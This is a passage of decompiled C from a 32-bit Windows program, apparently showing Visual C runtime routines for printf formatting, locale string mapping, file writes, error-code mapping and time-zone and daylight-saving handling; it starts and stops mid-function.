          if (uVar2 == 0) break;
          uVar2 = uVar2 - 1;
          WVar1 = *pWVar6;
          pWVar6 = (WCHAR *)((int)pWVar6 + 1);
        } while ((char)WVar1 != '\0');
        puVar10 = (undefined1 *)(~uVar2 - 1);
        break;
      case 'S':
        if ((local_24c & 0x830) == 0) {
          local_24c = local_24c | 0x800;
        }
      case 's':
        iVar12 = 0x7fffffff;
        if (local_244 != -1) {
          iVar12 = local_244;
        }
        local_248 = (WCHAR *)FUN_00412f50((int *)&param_3);
        if ((local_24c & 0x810) == 0) {
          pWVar6 = local_248;
          if (local_248 == (WCHAR *)0x0) {
            pWVar6 = (WCHAR *)PTR_DAT_0042b9c0;
            local_248 = (WCHAR *)PTR_DAT_0042b9c0;
          }
          for (; (iVar12 != 0 && (iVar12 = iVar12 + -1, (char)*pWVar6 != '\0'));
              pWVar6 = (WCHAR *)((int)pWVar6 + 1)) {
          }
          puVar10 = (undefined1 *)((int)pWVar6 - (int)local_248);
        }
        else {
          if (local_248 == (WCHAR *)0x0) {
            local_248 = (WCHAR *)PTR_DAT_0042b9c4;
          }
          local_230 = 1;
          for (pWVar6 = local_248; (iVar12 != 0 && (iVar12 = iVar12 + -1, *pWVar6 != L'\0'));
              pWVar6 = pWVar6 + 1) {
          }
          puVar10 = (undefined1 *)((int)pWVar6 - (int)local_248 >> 1);
        }
        break;
      case 'X':
        goto switchD_00412781_caseD_58;
      case 'Z':
        psVar3 = (short *)FUN_00412f50((int *)&param_3);
        if ((psVar3 == (short *)0x0) ||
           (local_248 = *(WCHAR **)(psVar3 + 2), local_248 == (WCHAR *)0x0)) {
          uVar2 = 0xffffffff;
          local_248 = (WCHAR *)PTR_DAT_0042b9c0;
          pcVar11 = PTR_DAT_0042b9c0;
          do {
            if (uVar2 == 0) break;
            uVar2 = uVar2 - 1;
            cVar8 = *pcVar11;
            pcVar11 = pcVar11 + 1;
          } while (cVar8 != '\0');
          puVar10 = (undefined1 *)(~uVar2 - 1);
        }
        else if ((local_24c & 0x800) == 0) {
          puVar10 = (undefined1 *)(int)*psVar3;
          local_230 = 0;
        }
        else {
          local_230 = 1;
          puVar10 = (undefined1 *)((uint)(int)*psVar3 >> 1);
        }
        break;
      case 'd':
      case 'i':
        local_22c = 10;
        local_24c = local_24c | 0x40;
        goto LAB_00412ab7;
      case 'n':
        piVar4 = (int *)FUN_00412f50((int *)&param_3);
        if ((local_24c & 0x20) == 0) {
          local_228 = 1;
          *piVar4 = local_240;
        }
        else {
          local_228 = 1;
          *(undefined2 *)piVar4 = (undefined2)local_240;
        }
        break;
      case 'o':
        local_22c = 8;
        if ((local_24c & 0x80) != 0) {
          local_24c = local_24c | 0x200;
        }
        goto LAB_00412ab7;
      case 'p':
        local_244 = 8;
switchD_00412781_caseD_58:
        local_224 = 7;
LAB_00412a72:
        local_22c = 0x10;
        if ((local_24c & 0x80) != 0) {
          local_23a = '0';
          local_239 = (char)local_224 + 'Q';
          local_238 = 2;
        }
        goto LAB_00412ab7;
      case 'u':
        local_22c = 10;
LAB_00412ab7:
        if ((local_24c & 0x8000) == 0) {
          if ((local_24c & 0x20) == 0) {
            if ((local_24c & 0x40) == 0) {
              uVar2 = FUN_00412f50((int *)&param_3);
              uVar13 = (ulonglong)uVar2;
            }
            else {
              iVar12 = FUN_00412f50((int *)&param_3);
              uVar13 = (ulonglong)iVar12;
            }
          }
          else if ((local_24c & 0x40) == 0) {
            uVar2 = FUN_00412f50((int *)&param_3);
            uVar13 = (ulonglong)uVar2 & 0xffffffff0000ffff;
          }
          else {
            uVar5 = FUN_00412f50((int *)&param_3);
            uVar13 = (ulonglong)(int)(short)uVar5;
          }
        }
        else {
          uVar13 = FUN_00412f70((int *)&param_3);
        }
        iVar12 = (int)(uVar13 >> 0x20);
        if ((((local_24c & 0x40) != 0) && (iVar12 == 0 || (longlong)uVar13 < 0)) &&
           ((longlong)uVar13 < 0)) {
          local_24c = local_24c | 0x100;
          uVar13 = CONCAT44(-(iVar12 + (uint)((int)uVar13 != 0)),-(int)uVar13);
        }
        iVar12 = (int)(uVar13 >> 0x20);
        if ((local_24c & 0x8000) == 0) {
          iVar12 = 0;
        }
        lVar15 = CONCAT44(iVar12,(int)uVar13);
        if (local_244 < 0) {
          local_244 = 1;
        }
        else {
          local_24c = local_24c & 0xfffffff7;
        }
        local_248 = (WCHAR *)register0x00000010;
        if ((int)uVar13 == 0 && iVar12 == 0) {
          local_238 = 0;
        }
        while( true ) {
          uVar2 = local_22c;
          pWVar6 = (WCHAR *)((int)local_248 + -1);
          iVar12 = local_244 + -1;
          if ((local_244 < 1) && (lVar15 == 0)) break;
          local_204 = (int)local_22c >> 0x1f;
          uVar16 = (uint)((ulonglong)lVar15 >> 0x20);
          uVar14 = __aullrem((uint)lVar15,uVar16,local_22c,local_204);
          iVar7 = (int)uVar14 + 0x30;
          lVar15 = __aulldiv((uint)lVar15,uVar16,uVar2,local_204);
          if (0x39 < iVar7) {
            iVar7 = iVar7 + local_224;
          }
          *(char *)pWVar6 = (char)iVar7;
          local_244 = iVar12;
          local_248 = pWVar6;
        }
        puVar10 = &uStack_1 + -(int)pWVar6;
        local_244 = iVar12;
        if (((local_24c & 0x200) != 0) &&
           (((char)*local_248 != '0' || (puVar10 == (undefined1 *)0x0)))) {
          puVar10 = &stack0x00000000 + -(int)pWVar6;
          *(char *)pWVar6 = '0';
          local_248 = pWVar6;
        }
        break;
      case 'x':
        local_224 = 0x27;
        goto LAB_00412a72;
      }
      if (local_228 == 0) {
        if ((local_24c & 0x40) != 0) {
          if ((local_24c & 0x100) == 0) {
            if ((local_24c & 1) == 0) {
              if ((local_24c & 2) == 0) goto LAB_00412c4f;
              local_23a = ' ';
            }
            else {
              local_23a = '+';
            }
          }
          else {
            local_23a = '-';
          }
          local_238 = 1;
        }
LAB_00412c4f:
        iVar12 = (local_234 - (int)puVar10) - local_238;
        if ((local_24c & 0xc) == 0) {
          FUN_00412ed0(0x20,iVar12,param_1,&local_240);
        }
        FUN_00412f10(&local_23a,local_238,param_1,&local_240);
        if (((local_24c & 8) != 0) && ((local_24c & 4) == 0)) {
          FUN_00412ed0(0x30,iVar12,param_1,&local_240);
        }
        if ((local_230 == 0) || (pWVar6 = local_248, puVar9 = puVar10, (int)puVar10 < 1)) {
          FUN_00412f10((char *)local_248,(int)puVar10,param_1,&local_240);
        }
        else {
          do {
            puVar9 = puVar9 + -1;
            iVar7 = FUN_004166a0(local_214,*pWVar6);
            if (iVar7 < 1) break;
            FUN_00412f10(local_214,iVar7,param_1,&local_240);
            pWVar6 = pWVar6 + 1;
          } while (puVar9 != (undefined1 *)0x0);
        }
        if ((local_24c & 4) != 0) {
          FUN_00412ed0(0x20,iVar12,param_1,&local_240);
        }
      }
    }
    cVar8 = *param_2;
    local_21c = CONCAT31(local_21c._1_3_,cVar8);
    pcVar11 = param_2;
  } while( true );
}



void __cdecl FUN_00412e80(uint param_1,int *param_2,int *param_3)

{
  int iVar1;
  uint uVar2;
  
  iVar1 = param_2[1];
  param_2[1] = iVar1 + -1;
  if (iVar1 + -1 < 0) {
    uVar2 = FUN_004123c0(param_1,param_2);
  }
  else {
    *(char *)*param_2 = (char)param_1;
    uVar2 = param_1 & 0xff;
    *param_2 = *param_2 + 1;
  }
  if (uVar2 == 0xffffffff) {
    *param_3 = -1;
    return;
  }
  *param_3 = *param_3 + 1;
  return;
}



void __cdecl FUN_00412ed0(uint param_1,int param_2,int *param_3,int *param_4)

{
  do {
    if (param_2 < 1) {
      return;
    }
    param_2 = param_2 + -1;
    FUN_00412e80(param_1,param_3,param_4);
  } while (*param_4 != -1);
  return;
}



void __cdecl FUN_00412f10(char *param_1,int param_2,int *param_3,int *param_4)

{
  char cVar1;
  
  do {
    if (param_2 < 1) {
      return;
    }
    param_2 = param_2 + -1;
    cVar1 = *param_1;
    param_1 = param_1 + 1;
    FUN_00412e80((int)cVar1,param_3,param_4);
  } while (*param_4 != -1);
  return;
}



undefined4 __cdecl FUN_00412f50(int *param_1)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)*param_1;
  *param_1 = (int)(puVar1 + 1);
  return *puVar1;
}



undefined8 __cdecl FUN_00412f70(int *param_1)

{
  undefined8 *puVar1;
  
  puVar1 = (undefined8 *)*param_1;
  *param_1 = (int)(puVar1 + 1);
  return *puVar1;
}



undefined4 __cdecl FUN_00412f90(undefined4 *param_1)

{
  undefined2 *puVar1;
  undefined2 *puVar2;
  
  puVar1 = (undefined2 *)*param_1;
  puVar2 = puVar1 + 2;
  *param_1 = puVar2;
  return CONCAT22((short)((uint)puVar2 >> 0x10),*puVar1);
}



int __cdecl
FUN_00412fc0(LCID param_1,uint param_2,char *param_3,LPCWSTR param_4,LPWSTR param_5,int param_6,
            UINT param_7,int param_8)

{
  int iVar1;
  LPCWSTR cbMultiByte;
  LPCWSTR lpWideCharStr;
  int iVar2;
  
  if (DAT_0042d730 == 0) {
    iVar1 = LCMapStringW(0,0x100,(LPCWSTR)&lpSrcStr_00426298,1,(LPWSTR)0x0,0);
    if (iVar1 == 0) {
      iVar1 = LCMapStringA(0,0x100,(LPCSTR)&lpSrcStr_00426294,1,(LPSTR)0x0,0);
      if (iVar1 == 0) {
        return 0;
      }
      DAT_0042d730 = 2;
    }
    else {
      DAT_0042d730 = 1;
    }
  }
  cbMultiByte = param_4;
  if (0 < (int)param_4) {
    cbMultiByte = (LPCWSTR)FUN_00418e20(param_3,(int)param_4);
  }
  if (DAT_0042d730 == 2) {
    iVar1 = LCMapStringA(param_1,param_2,param_3,(int)cbMultiByte,(LPSTR)param_5,param_6);
    return iVar1;
  }
  if (DAT_0042d730 != 1) {
    return DAT_0042d730;
  }
  param_4 = (LPCWSTR)0x0;
  if (param_7 == 0) {
    param_7 = DAT_0042d728;
  }
  iVar1 = MultiByteToWideChar(param_7,(-(uint)(param_8 != 0) & 8) + 1,param_3,(int)cbMultiByte,
                              (LPWSTR)0x0,0);
  if (iVar1 == 0) {
    return 0;
  }
  lpWideCharStr = (LPCWSTR)FUN_0040f650(iVar1 * 2);
  if (lpWideCharStr == (LPCWSTR)0x0) {
    return 0;
  }
  iVar2 = MultiByteToWideChar(param_7,1,param_3,(int)cbMultiByte,lpWideCharStr,iVar1);
  if ((iVar2 != 0) &&
     (iVar2 = LCMapStringW(param_1,param_2,lpWideCharStr,iVar1,(LPWSTR)0x0,0), iVar2 != 0)) {
    if ((param_2 & 0x400) == 0) {
      param_4 = (LPCWSTR)FUN_0040f650(iVar2 * 2);
      if ((param_4 == (LPCWSTR)0x0) ||
         (iVar1 = LCMapStringW(param_1,param_2,lpWideCharStr,iVar1,param_4,iVar2), iVar1 == 0))
      goto LAB_004131c8;
      if (param_6 == 0) {
        iVar2 = WideCharToMultiByte(param_7,0x220,param_4,iVar2,(LPSTR)0x0,0,(LPCSTR)0x0,(LPBOOL)0x0
                                   );
        iVar1 = iVar2;
      }
      else {
        iVar2 = WideCharToMultiByte(param_7,0x220,param_4,iVar2,(LPSTR)param_5,param_6,(LPCSTR)0x0,
                                    (LPBOOL)0x0);
        iVar1 = iVar2;
      }
    }
    else {
      if (param_6 == 0) goto LAB_0041312f;
      if (param_6 < iVar2) goto LAB_004131c8;
      iVar1 = LCMapStringW(param_1,param_2,lpWideCharStr,iVar1,param_5,param_6);
    }
    if (iVar1 != 0) {
LAB_0041312f:
      FUN_0040f5e0((undefined *)lpWideCharStr);
      FUN_0040f5e0((undefined *)param_4);
      return iVar2;
    }
  }
LAB_004131c8:
  FUN_0040f5e0((undefined *)lpWideCharStr);
  FUN_0040f5e0((undefined *)param_4);
  return 0;
}



int __cdecl FUN_004132b0(uint param_1,char *param_2,uint param_3)

{
  int iVar1;
  DWORD *pDVar2;
  
  if ((param_1 < DAT_0042ee60) &&
     ((*(byte *)((&DAT_0042ed60)[(int)param_1 >> 5] + 4 + (param_1 & 0x1f) * 0x24) & 1) != 0)) {
    FUN_00415610(param_1);
    iVar1 = FUN_00413330(param_1,param_2,param_3);
    FUN_00415680(param_1);
    return iVar1;
  }
  pDVar2 = FUN_004137e0();
  *pDVar2 = 9;
  pDVar2 = FUN_004137f0();
  *pDVar2 = 0;
  return -1;
}



int __cdecl FUN_00413330(uint param_1,char *param_2,uint param_3)

{
  int *piVar1;
  char cVar2;
  char *pcVar3;
  BOOL BVar4;
  DWORD *pDVar5;
  int iVar6;
  char *pcVar7;
  DWORD local_41c;
  undefined *local_414;
  DWORD local_410;
  int local_40c;
  int *local_408;
  char local_404 [1028];
  
  local_41c = 0;
  local_40c = 0;
  if (param_3 == 0) {
    return 0;
  }
  piVar1 = &DAT_0042ed60 + ((int)param_1 >> 5);
  iVar6 = (param_1 & 0x1f) * 0x24;
  local_408 = piVar1;
  if ((*(byte *)(iVar6 + 4 + *piVar1) & 0x20) != 0) {
    FUN_00413880(param_1,0,2);
  }
  if ((*(byte *)((undefined4 *)(*piVar1 + iVar6) + 1) & 0x80) == 0) {
    BVar4 = WriteFile(*(HANDLE *)(*piVar1 + iVar6),param_2,param_3,&local_410,(LPOVERLAPPED)0x0);
    if (BVar4 == 0) {
      local_414 = (undefined *)GetLastError();
    }
    else {
      local_41c = local_410;
      local_414 = (undefined *)0x0;
    }
  }
  else {
    local_414 = (undefined *)0x0;
    pcVar7 = param_2;
    if (param_3 != 0) {
      do {
        pcVar3 = local_404;
        do {
          if (param_3 <= (uint)((int)pcVar7 - (int)param_2)) break;
          cVar2 = *pcVar7;
          pcVar7 = pcVar7 + 1;
          if (cVar2 == '\n') {
            *pcVar3 = '\r';
            local_40c = local_40c + 1;
            pcVar3 = pcVar3 + 1;
          }
          *pcVar3 = cVar2;
          pcVar3 = pcVar3 + 1;
        } while ((int)pcVar3 - (int)local_404 < 0x400);
        BVar4 = WriteFile(*(HANDLE *)(iVar6 + *local_408),local_404,(int)pcVar3 - (int)local_404,
                          &local_410,(LPOVERLAPPED)0x0);
        if (BVar4 == 0) {
          local_414 = (undefined *)GetLastError();
          break;
        }
        local_41c = local_41c + local_410;
        if (((int)local_410 < (int)pcVar3 - (int)local_404) ||
           (param_3 <= (uint)((int)pcVar7 - (int)param_2))) break;
      } while( true );
    }
  }
  if (local_41c != 0) {
    return local_41c - local_40c;
  }
  if (local_414 == (undefined *)0x0) {
    if (((*(byte *)(iVar6 + 4 + *local_408) & 0x40) != 0) && (*param_2 == '\x1a')) {
      return 0;
    }
    pDVar5 = FUN_004137e0();
    *pDVar5 = 0x1c;
    pDVar5 = FUN_004137f0();
    *pDVar5 = 0;
    return -1;
  }
  if (local_414 != (undefined *)0x5) {
    FUN_00413760(local_414);
    return -1;
  }
  pDVar5 = FUN_004137e0();
  *pDVar5 = 9;
  pDVar5 = FUN_004137f0();
  *pDVar5 = 5;
  return -1;
}



void __cdecl FUN_00413760(undefined *param_1)

{
  DWORD *pDVar1;
  undefined **ppuVar2;
  int iVar3;
  
  pDVar1 = FUN_004137f0();
  iVar3 = 0;
  *pDVar1 = (DWORD)param_1;
  ppuVar2 = (undefined **)&DAT_0042bb28;
  do {
    if (param_1 == *ppuVar2) {
      pDVar1 = FUN_004137e0();
      *pDVar1 = *(DWORD *)(iVar3 * 8 + 0x42bb2c);
      return;
    }
    ppuVar2 = ppuVar2 + 2;
    iVar3 = iVar3 + 1;
  } while (ppuVar2 < &PTR_DAT_0042bc90);
  if (((undefined *)0x12 < param_1) && (param_1 < (undefined *)0x25)) {
    pDVar1 = FUN_004137e0();
    *pDVar1 = 0xd;
    return;
  }
  if (((undefined *)0xbb < param_1) && (param_1 < (undefined *)0xcb)) {
    pDVar1 = FUN_004137e0();
    *pDVar1 = 8;
    return;
  }
  pDVar1 = FUN_004137e0();
  *pDVar1 = 0x16;
  return;
}



DWORD * FUN_004137e0(void)

{
  DWORD *pDVar1;
  
  pDVar1 = FUN_00413de0();
  return pDVar1 + 2;
}



DWORD * FUN_004137f0(void)

{
  DWORD *pDVar1;
  
  pDVar1 = FUN_00413de0();
  return pDVar1 + 3;
}



DWORD __cdecl FUN_00413800(uint param_1,LONG param_2,DWORD param_3)

{
  DWORD DVar1;
  DWORD *pDVar2;
  
  if ((param_1 < DAT_0042ee60) &&
     ((*(byte *)((&DAT_0042ed60)[(int)param_1 >> 5] + 4 + (param_1 & 0x1f) * 0x24) & 1) != 0)) {
    FUN_00415610(param_1);
    DVar1 = FUN_00413880(param_1,param_2,param_3);
    FUN_00415680(param_1);
    return DVar1;
  }
  pDVar2 = FUN_004137e0();
  *pDVar2 = 9;
  pDVar2 = FUN_004137f0();
  *pDVar2 = 0;
  return 0xffffffff;
}



DWORD __cdecl FUN_00413880(uint param_1,LONG param_2,DWORD param_3)

{
  HANDLE hFile;
  DWORD *pDVar1;
  DWORD DVar2;
  undefined *puVar3;
  
  hFile = (HANDLE)FUN_004155c0(param_1);
  if (hFile == (HANDLE)0xffffffff) {
    pDVar1 = FUN_004137e0();
    *pDVar1 = 9;
    return 0xffffffff;
  }
  DVar2 = SetFilePointer(hFile,param_2,(PLONG)0x0,param_3);
  if (DVar2 == 0xffffffff) {
    puVar3 = (undefined *)GetLastError();
  }
  else {
    puVar3 = (undefined *)0x0;
  }
  if (puVar3 != (undefined *)0x0) {
    FUN_00413760(puVar3);
    return 0xffffffff;
  }
  *(byte *)((&DAT_0042ed60)[(int)param_1 >> 5] + 4 + (param_1 & 0x1f) * 0x24) =
       *(byte *)((&DAT_0042ed60)[(int)param_1 >> 5] + 4 + (param_1 & 0x1f) * 0x24) & 0xfd;
  return DVar2;
}



int __cdecl
FUN_00413ab0(int param_1,int param_2,int param_3,int param_4,int param_5,int param_6,int param_7)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  tm local_24;
  
  uVar2 = param_1 - 0x76c;
  if (((int)uVar2 < 0x46) || (0x8a < (int)uVar2)) {
    return -1;
  }
  iVar3 = *(int *)(&DAT_0042c9d4 + param_2 * 4) + param_3;
  if (((uVar2 & 3) == 0) && (2 < param_2)) {
    iVar3 = iVar3 + 1;
  }
  FUN_00413e60();
  local_24.tm_hour = param_4;
  local_24.tm_mon = param_2 + -1;
  iVar1 = param_6 + (param_5 +
                    (param_4 + ((param_1 + -0x76d >> 2) + uVar2 * 0x16d + iVar3) * 0x18) * 0x3c) *
                    0x3c + 0x7c558180 + DAT_0042bf10;
  if (param_7 != 1) {
    if (param_7 != -1) {
      return iVar1;
    }
    if (DAT_0042bf14 == 0) {
      return iVar1;
    }
    local_24.tm_year = uVar2;
    local_24.tm_yday = iVar3;
    iVar3 = __isindst(&local_24);
    if (iVar3 == 0) {
      return iVar1;
    }
  }
  return iVar1 + DAT_0042bf18;
}



undefined4 FUN_00413d60(void)

{
  DWORD *lpTlsValue;
  BOOL BVar1;
  DWORD DVar2;
  
  FUN_004119c0();
  DAT_0042bfa8 = TlsAlloc();
  if (DAT_0042bfa8 != 0xffffffff) {
    lpTlsValue = (DWORD *)FUN_00417bb0(1,0x74);
    if (lpTlsValue != (DWORD *)0x0) {
      BVar1 = TlsSetValue(DAT_0042bfa8,lpTlsValue);
      if (BVar1 != 0) {
        FUN_00413dc0((int)lpTlsValue);
        DVar2 = GetCurrentThreadId();
        *lpTlsValue = DVar2;
        lpTlsValue[1] = 0xffffffff;
        return 1;
      }
    }
  }
  return 0;
}



void __cdecl FUN_00413dc0(int param_1)

{
  *(undefined **)(param_1 + 0x50) = &DAT_0042c0f0;
  *(undefined4 *)(param_1 + 0x14) = 1;
  return;
}



DWORD * FUN_00413de0(void)

{
  DWORD dwErrCode;
  DWORD *lpTlsValue;
  BOOL BVar1;
  DWORD DVar2;
  
  dwErrCode = GetLastError();
  lpTlsValue = TlsGetValue(DAT_0042bfa8);
  if (lpTlsValue == (DWORD *)0x0) {
    lpTlsValue = (DWORD *)FUN_00417bb0(1,0x74);
    if (lpTlsValue != (DWORD *)0x0) {
      BVar1 = TlsSetValue(DAT_0042bfa8,lpTlsValue);
      if (BVar1 != 0) {
        FUN_00413dc0((int)lpTlsValue);
        DVar2 = GetCurrentThreadId();
        *lpTlsValue = DVar2;
        lpTlsValue[1] = 0xffffffff;
        SetLastError(dwErrCode);
        return lpTlsValue;
      }
    }
    __amsg_exit(0x10);
  }
  SetLastError(dwErrCode);
  return lpTlsValue;
}



void FUN_00413e60(void)

{
  if (DAT_0042d7f0 == 0) {
    FUN_004119f0(0xb);
    if (DAT_0042d7f0 == 0) {
      FUN_00413ea0();
      DAT_0042d7f0 = DAT_0042d7f0 + 1;
    }
    FUN_00411a70(0xb);
  }
  return;
}



void FUN_00413ea0(void)

{
  byte bVar1;
  byte bVar2;
  byte *pbVar3;
  DWORD DVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  byte *pbVar8;
  byte *pbVar9;
  bool bVar10;
  
  FUN_004119f0(0xc);
  DAT_0042d738 = 0;
  DAT_0042bfc0 = 0xffffffff;
  DAT_0042bfb0 = 0xffffffff;
  pbVar3 = (byte *)FUN_00417fb0(&DAT_004262e0);
  if (pbVar3 == (byte *)0x0) {
    FUN_00411a70(0xc);
    DVar4 = GetTimeZoneInformation((LPTIME_ZONE_INFORMATION)&lpTimeZoneInformation_0042d740);
    if (DVar4 == 0xffffffff) {
      return;
    }
    DAT_0042d738 = 1;
    DAT_0042bf10 = (int)lpTimeZoneInformation_0042d740 * 0x3c;
    if (DAT_0042d786 != 0) {
      DAT_0042bf10 = DAT_0042bf10 + DAT_0042d794 * 0x3c;
    }
    if ((DAT_0042d7da == 0) || (DAT_0042d7e8 == 0)) {
      DAT_0042bf14 = 0;
      DAT_0042bf18 = 0;
    }
    else {
      DAT_0042bf14 = 1;
      DAT_0042bf18 = (DAT_0042d7e8 - DAT_0042d794) * 0x3c;
    }
    FUN_00417d00(PTR_DAT_0042bfa0,(LPCWSTR)&DAT_0042d744,0x40);
    FUN_00417d00(PTR_DAT_0042bfa4,(LPCWSTR)&DAT_0042d798,0x40);
    PTR_DAT_0042bfa4[0x3f] = 0;
    PTR_DAT_0042bfa0[0x3f] = 0;
    return;
  }
  if (*pbVar3 != 0) {
    pbVar8 = pbVar3;
    pbVar9 = DAT_0042d7ec;
    if (DAT_0042d7ec != (byte *)0x0) {
      do {
        bVar1 = *pbVar8;
        bVar10 = bVar1 < *pbVar9;
        if (bVar1 != *pbVar9) {
LAB_00413ff7:
          iVar5 = (1 - (uint)bVar10) - (uint)(bVar10 != 0);
          goto LAB_00413ffc;
        }
        if (bVar1 == 0) break;
        bVar1 = pbVar8[1];
        bVar10 = bVar1 < pbVar9[1];
        if (bVar1 != pbVar9[1]) goto LAB_00413ff7;
        pbVar8 = pbVar8 + 2;
        pbVar9 = pbVar9 + 2;
      } while (bVar1 != 0);
      iVar5 = 0;
LAB_00413ffc:
      if (iVar5 == 0) goto LAB_00414169;
    }
    FUN_0040f5e0(DAT_0042d7ec);
    uVar6 = 0xffffffff;
    pbVar8 = pbVar3;
    do {
      if (uVar6 == 0) break;
      uVar6 = uVar6 - 1;
      bVar1 = *pbVar8;
      pbVar8 = pbVar8 + 1;
    } while (bVar1 != 0);
    DAT_0042d7ec = (byte *)FUN_0040f650(~uVar6);
    if (DAT_0042d7ec != (byte *)0x0) {
      uVar6 = 0xffffffff;
      pbVar8 = pbVar3;
      do {
        pbVar9 = pbVar8;
        if (uVar6 == 0) break;
        uVar6 = uVar6 - 1;
        pbVar9 = pbVar8 + 1;
        bVar1 = *pbVar8;
        pbVar8 = pbVar9;
      } while (bVar1 != 0);
      uVar6 = ~uVar6;
      pbVar8 = pbVar9 + -uVar6;
      pbVar9 = DAT_0042d7ec;
      for (uVar7 = uVar6 >> 2; uVar7 != 0; uVar7 = uVar7 - 1) {
        *(undefined4 *)pbVar9 = *(undefined4 *)pbVar8;
        pbVar8 = pbVar8 + 4;
        pbVar9 = pbVar9 + 4;
      }
      for (uVar6 = uVar6 & 3; uVar6 != 0; uVar6 = uVar6 - 1) {
        *pbVar9 = *pbVar8;
        pbVar8 = pbVar8 + 1;
        pbVar9 = pbVar9 + 1;
      }
      FUN_00411a70(0xc);
      _strncpy(PTR_DAT_0042bfa0,(char *)pbVar3,3);
      pbVar8 = pbVar3 + 3;
      PTR_DAT_0042bfa0[3] = 0;
      bVar1 = *pbVar8;
      if (bVar1 == 0x2d) {
        pbVar8 = pbVar3 + 4;
      }
      iVar5 = FUN_0040f720(pbVar8);
      DAT_0042bf10 = iVar5 * 0xe10;
      for (; (bVar2 = *pbVar8, bVar2 == 0x2b || (('/' < (char)bVar2 && ((char)bVar2 < ':'))));
          pbVar8 = pbVar8 + 1) {
      }
      if (*pbVar8 == 0x3a) {
        pbVar8 = pbVar8 + 1;
        iVar5 = FUN_0040f720(pbVar8);
        DAT_0042bf10 = DAT_0042bf10 + iVar5 * 0x3c;
        bVar2 = *pbVar8;
        while (('/' < (char)bVar2 && ((char)bVar2 < ':'))) {
          pbVar3 = pbVar8 + 1;
          pbVar8 = pbVar8 + 1;
          bVar2 = *pbVar3;
        }
        if (*pbVar8 == 0x3a) {
          pbVar8 = pbVar8 + 1;
          iVar5 = FUN_0040f720(pbVar8);
          DAT_0042bf10 = DAT_0042bf10 + iVar5;
          bVar2 = *pbVar8;
          while (('/' < (char)bVar2 && ((char)bVar2 < ':'))) {
            pbVar3 = pbVar8 + 1;
            pbVar8 = pbVar8 + 1;
            bVar2 = *pbVar3;
          }
        }
      }
      if (bVar1 == 0x2d) {
        DAT_0042bf10 = -DAT_0042bf10;
      }
      DAT_0042bf14 = (int)(char)*pbVar8;
      if (DAT_0042bf14 == 0) {
        *PTR_DAT_0042bfa4 = 0;
        return;
      }
      _strncpy(PTR_DAT_0042bfa4,(char *)pbVar8,3);
      PTR_DAT_0042bfa4[3] = 0;
      return;
    }
  }
LAB_00414169:
  FUN_00411a70(0xc);
  return;
}



// Library Function - Single Match
//  __isindst
// 
// Library: Visual Studio 1998 Release

int __cdecl __isindst(tm *_Time)

{
  bool bVar1;
  undefined3 extraout_var;
  
  FUN_004119f0(0xb);
  bVar1 = FUN_004141b0(&_Time->tm_sec);
  FUN_00411a70(0xb);
  return CONCAT31(extraout_var,bVar1);
}



bool __cdecl FUN_004141b0(int *param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  
  if (DAT_0042bf14 == 0) {
    return false;
  }
  uVar7 = param_1[5];
  if ((uVar7 == DAT_0042bfb0) && (uVar7 == DAT_0042bfc0)) goto LAB_00414384;
  if (DAT_0042d738 == 0) {
    FUN_00414420(1,1,uVar7,4,1,0,0,2,0,0,0);
    uVar7 = param_1[5];
    uVar11 = 0;
    uVar3 = 0;
    uVar10 = 0;
    uVar4 = 2;
    uVar1 = 0;
    uVar9 = 5;
    uVar8 = 10;
LAB_00414378:
    uVar5 = 0;
    iVar6 = 1;
  }
  else {
    if (DAT_0042d7d8 != 0) {
      uVar10 = (uint)DAT_0042d7dc._2_2_;
      uVar3 = 0;
      uVar1 = 0;
    }
    else {
      uVar3 = DAT_0042d7dc & 0xffff;
      uVar10 = 0;
      uVar1 = (uint)DAT_0042d7dc._2_2_;
    }
    FUN_00414420(1,(uint)(DAT_0042d7d8 == 0),uVar7,(uint)DAT_0042d7da,uVar1,uVar3,uVar10,
                 DAT_0042d7e0 & 0xffff,DAT_0042d7e0 >> 0x10,DAT_0042d7e4 & 0xffff,
                 DAT_0042d7e4 >> 0x10);
    if (DAT_0042d784 == 0) {
      uVar11 = (uint)DAT_0042d790._2_2_;
      uVar3 = DAT_0042d790 & 0xffff;
      uVar10 = (uint)DAT_0042d78c._2_2_;
      uVar4 = DAT_0042d78c & 0xffff;
      uVar1 = DAT_0042d788 & 0xffff;
      uVar9 = (uint)DAT_0042d788._2_2_;
      uVar8 = (uint)DAT_0042d786;
      uVar7 = param_1[5];
      goto LAB_00414378;
    }
    uVar11 = (uint)DAT_0042d790._2_2_;
    uVar3 = DAT_0042d790 & 0xffff;
    uVar10 = (uint)DAT_0042d78c._2_2_;
    uVar5 = (uint)DAT_0042d788._2_2_;
    uVar4 = DAT_0042d78c & 0xffff;
    uVar7 = param_1[5];
    uVar8 = (uint)DAT_0042d786;
    uVar1 = 0;
    uVar9 = 0;
    iVar6 = 0;
  }
  FUN_00414420(0,iVar6,uVar7,uVar8,uVar9,uVar1,uVar5,uVar4,uVar10,uVar3,uVar11);
LAB_00414384:
  iVar6 = param_1[7];
  if (DAT_0042bfb4 < DAT_0042bfc4) {
    if ((iVar6 < DAT_0042bfb4) || (DAT_0042bfc4 < iVar6)) {
      return false;
    }
    if ((DAT_0042bfb4 < iVar6) && (iVar6 < DAT_0042bfc4)) {
      return true;
    }
  }
  else {
    if ((iVar6 < DAT_0042bfc4) || (DAT_0042bfb4 < iVar6)) {
      return true;
    }
    if ((DAT_0042bfc4 < iVar6) && (iVar6 < DAT_0042bfb4)) {
      return false;
    }
  }
  iVar2 = (*param_1 + (param_1[1] + param_1[2] * 0x3c) * 0x3c) * 1000;
  if (iVar6 != DAT_0042bfb4) {
    return iVar2 < DAT_0042bfc8;
  }
  return DAT_0042bfb8 <= iVar2;
}



void __cdecl
FUN_00414420(int param_1,int param_2,uint param_3,int param_4,int param_5,int param_6,int param_7,
            int param_8,int param_9,int param_10,int param_11)

{
  int iVar1;
  int iVar2;
  
  if (param_2 == 1) {
    if ((param_3 & 3) == 0) {
      iVar1 = *(int *)(&DAT_0042c99c + param_4 * 4);
    }
    else {
      iVar1 = *(int *)(&DAT_0042c9d4 + param_4 * 4);
    }
    iVar2 = (int)(((int)(param_3 - 1) >> 2) + -0x63db + param_3 * 0x16d + iVar1 + 1) % 7;
    if (iVar2 < param_6) {
